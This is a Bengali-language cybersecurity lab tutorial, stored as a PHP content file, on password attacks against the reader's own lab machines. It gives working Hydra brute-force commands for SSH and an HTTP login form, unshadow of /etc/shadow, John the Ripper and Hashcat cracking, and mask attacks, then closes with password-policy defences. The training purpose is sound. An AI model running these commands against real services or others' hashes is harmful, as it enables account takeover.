<?php
return [
    'title'   => 'Cyber Security Lab 10: Password Attacks ও Cracking – Hydra, John the Ripper, Hashcat ও Wordlist',
    'cat'     => 'security',
    'date'    => '2026-11-03',
    'level'   => 'Intermediate',
    'time'    => '65 min lab',
    'image'   => '/images/blog/sec-lab-10-password-attacks-cracking.svg',
    'summary' => 'Hash ও password-এর ধরন, online brute force (Hydra দিয়ে SSH ও HTTP form), offline cracking (John ও Hashcat দিয়ে /etc/shadow ও NTLM), wordlist ও rule, mask attack, এবং শক্তিশালী password policy – নিজের lab-এর hash-এ।',
    'lab'     => <<<'LAB'
@overview
Password এখনো নিরাপত্তার দুর্বলতম কড়ি। দুই ধরনের আক্রমণ:

ধরন | কীভাবে | tool
Online | live service-এ login চেষ্টা (ধীর, lockout) | Hydra, Medusa
Offline | চুরি করা hash crack করা (দ্রুত, নীরব) | John, Hashcat

Hash: password-এর one-way রূপ। দুর্বল (MD5, SHA1, unsalted) দ্রুত crack হয়; শক্ত (bcrypt, argon2, salt সহ) কঠিন।

> warn: শুধু নিজের lab-এর service ও নিজের dump করা hash (Lab 8)-এ। অন্যের account-এ brute force অপরাধ।

@scenario
Lab 5-এর Metasploitable (SSH) ও Lab 8-এ DVWA থেকে পাওয়া hash। লক্ষ্য: online brute (SSH, DVWA login), offline crack (shadow, NTLM, DVWA hash), ও শেখা কোন password দ্রুত ভাঙে।

@objectives
- Hash ধরন চেনা
- Wordlist ও rule
- Hydra: SSH ও HTTP form brute
- John the Ripper: shadow
- Hashcat: NTLM, raw-MD5, mode
- Mask ও rule attack
- Password policy সুপারিশ

@requirements
- Lab 5-এর Kali ও Metasploitable
- rockyou.txt (`/usr/share/wordlists/rockyou.txt.gz` → gunzip)
- Lab 8-এর dump করা hash

@topology
Wordlist → online (Hydra) / offline (John, Hashcat) → password। (উপরের diagram)

@table
Hash | mode (hashcat) | উদাহরণ
MD5 | 0 | 5f4dcc3b5aa765d61d8327deb882cf99 (password)
SHA1 | 100 | —
NTLM | 1000 | Windows
sha512crypt ($6$) | 1800 | Linux /etc/shadow
bcrypt ($2) | 3200 | ভালো (ধীর)

@step Hash চেনা ও wordlist
#purpose
ভুল mode-এ crack হয় না; আগে hash চিনতে হবে।
#config
[[term title="Identify hash and prep wordlist"]]
$ hashid '5f4dcc3b5aa765d61d8327deb882cf99'
[+] MD5
$ gunzip -k /usr/share/wordlists/rockyou.txt.gz
$ wc -l /usr/share/wordlists/rockyou.txt      # ~14M passwords
[[/term]]
#explain
- `hashid`/`hash-identifier` format অনুমান করে। `$6$`=sha512crypt (Linux), `$2b$`=bcrypt, 32 hex=MD5/NTLM।
- **rockyou.txt** আসল ফাঁস হওয়া password list – সবচেয়ে ব্যবহৃত। বড় নিরাপত্তা শিক্ষা: মানুষ অনুমানযোগ্য password দেয়।
#expected
Hash type জানা, wordlist প্রস্তুত।

@step Hydra: online brute force
#purpose
Live service-এ username/password চেষ্টা।
#config
[[term title="SSH and HTTP form"]]
$ hydra -l msfadmin -P /usr/share/wordlists/rockyou.txt ssh://192.168.56.20 -t 4
$ hydra -L users.txt -P passwords.txt 192.168.56.20 http-post-form \
    "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed" -t 8
[[/term]]
#explain
- `-l` একক user, `-L` list; `-p`/`-P` একই।
- HTTP form-এ failure string ("Login failed") দিয়ে Hydra বোঝে কোনটা ভুল।
- Online ধীর ও **lockout/log fire করে** (Lab 17-এ SIEM এটা ধরবে) – তাই password spray (এক password, অনেক user) বেশি চালু।
#expected
Valid credential পাওয়া গেলে দেখায়।

@step John the Ripper: shadow crack
#purpose
Linux /etc/shadow crack।
#config
[[term title="Crack /etc/shadow"]]
$ sudo unshadow /etc/passwd /etc/shadow > hashes.txt      # lab machine-এর
$ john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
$ john --show hashes.txt
msfadmin:msfadmin:...
[[/term]]
#explain
- `unshadow` passwd ও shadow জোড়া লাগায়।
- John নিজে hash format detect করে; না পারলে `--format=sha512crypt`।
- sha512crypt ইচ্ছাকৃতভাবে ধীর (hashcat-এ H/s কম), তাই শক্ত password crack-এ সময় লাগে।
#expected
দুর্বল password crack হয়।

@step Hashcat: GPU-চালিত cracking
#purpose
দ্রুত offline cracking (NTLM, MD5, DVWA hash)।
#config
[[term title="Hashcat modes"]]
$ hashcat -m 0 -a 0 md5hashes.txt /usr/share/wordlists/rockyou.txt    # MD5 (DVWA)
$ hashcat -m 1000 -a 0 ntlm.txt /usr/share/wordlists/rockyou.txt       # NTLM (Lab 14)
$ hashcat -m 0 md5hashes.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule   # rules
$ hashcat --show -m 0 md5hashes.txt
[[/term]]
#explain
- `-m` hash mode, `-a 0` wordlist attack, `-a 3` mask।
- **Rule** (best64, d3ad0ne) word-এ mutation যোগ করে (password→Password1!, p@ssw0rd) – একই list থেকে অনেক বেশি।
- GPU থাকলে billions/sec; VM-এ CPU ধীর (তবু MD5/NTLM দ্রুত)।
#expected
MD5/NTLM crack হয়।

@step Mask attack
#purpose
Password-এর গঠন জানা থাকলে (যেমন Company@2026) দ্রুত।
#config
[[term title="Mask attack"]]
$ hashcat -m 0 -a 3 md5hashes.txt '?u?l?l?l?l?d?d?d?d'     # Abcde2026
$ hashcat -m 1000 -a 3 ntlm.txt 'Summer?d?d?d?d'
[[/term]]
#explain
`?u`=upper, `?l`=lower, `?d`=digit, `?s`=symbol, `?a`=all। Pattern জানা থাকলে brute-এর জায়গা অনেক ছোট হয়। Org-এর পুরনো leaked password দেখে pattern বোঝা যায়।
#expected
Pattern-ভিত্তিক password দ্রুত।

@step Password policy সুপারিশ (defence)
#purpose
Crack শেখার লক্ষ্য – সুরক্ষা।
#config
ব্যবস্থা | কেন
দীর্ঘ passphrase (৪+ random শব্দ) | brute space বিশাল
MFA | password ভাঙলেও ঢোকা যায় না
bcrypt/argon2 + salt | offline crack ধীর, একই hash নয়
Account lockout / rate limit | online brute বন্ধ
Breached password check | rockyou-র মতো list ব্লক
Unique password (manager) | এক leak সবখানে নয়
#explain
সবচেয়ে বড় শিক্ষা: দৈর্ঘ্য > জটিলতা। `Tr0ub4dor&3` থেকে `correct horse battery staple` অনেক শক্ত ও মনে রাখা সহজ।
#expected
একটা policy সুপারিশ লেখা।

@verify
[[term title="Verify"]]
$ john --show hashes.txt
$ hashcat --show -m 0 md5hashes.txt
[[/term]]
- দুর্বল password crack হয়েছে, শক্তগুলো হয়নি।
- Online ও offline দুই পদ্ধতি বোঝা।
- Policy সুপারিশ তৈরি।

@trouble
Problem | Cause | Fix
Hydra সব fail | lockout বা form string ভুল | failure string ঠিক, -t কম
John কিছু crack করে না | format ভুল বা শক্ত pw | `--format=`, rule/mask
Hashcat "no hashes loaded" | format/mode ভুল | hash per line, সঠিক -m
খুব ধীর | VM/CPU | MD5/NTLM দিয়ে শুরু, rule
"exhausted" | wordlist-এ নেই | বড় list, rule, mask

@summary
Hash ধরন চিনে Hydra দিয়ে online brute (SSH, HTTP form), John দিয়ে shadow, Hashcat দিয়ে NTLM/MD5 crack, rule ও mask attack করলাম এবং শক্তিশালী password policy সুপারিশ করলাম – নিজের lab-এর hash ও service-এ।

@outcomes
- Online ও offline attack-এর পার্থক্য বুঝবেন
- Hydra, John, Hashcat ব্যবহার করতে পারবেন
- Wordlist, rule ও mask প্রয়োগ করতে পারবেন
- কার্যকর password defence সুপারিশ করতে পারবেন

@practice
1. Lab 14-এ Kerberoast করা hash Hashcat (-m 13100) দিয়ে crack করুন।
2. নিজের একটা পুরনো password rockyou-তে আছে কিনা দেখুন (`grep`)।
3. একটা custom wordlist বানান (company নাম + বছর + rule)।

@seo
description: Cyber Security Lab 10 বাংলায়: password attacks, Hydra online brute force SSH HTTP, John the Ripper shadow, Hashcat NTLM MD5, wordlist rule mask attack ও password policy – নিজের lab-এ।
keywords: password cracking bangla, hydra brute force, john the ripper, hashcat, rockyou wordlist, mask attack, password policy
LAB,
];
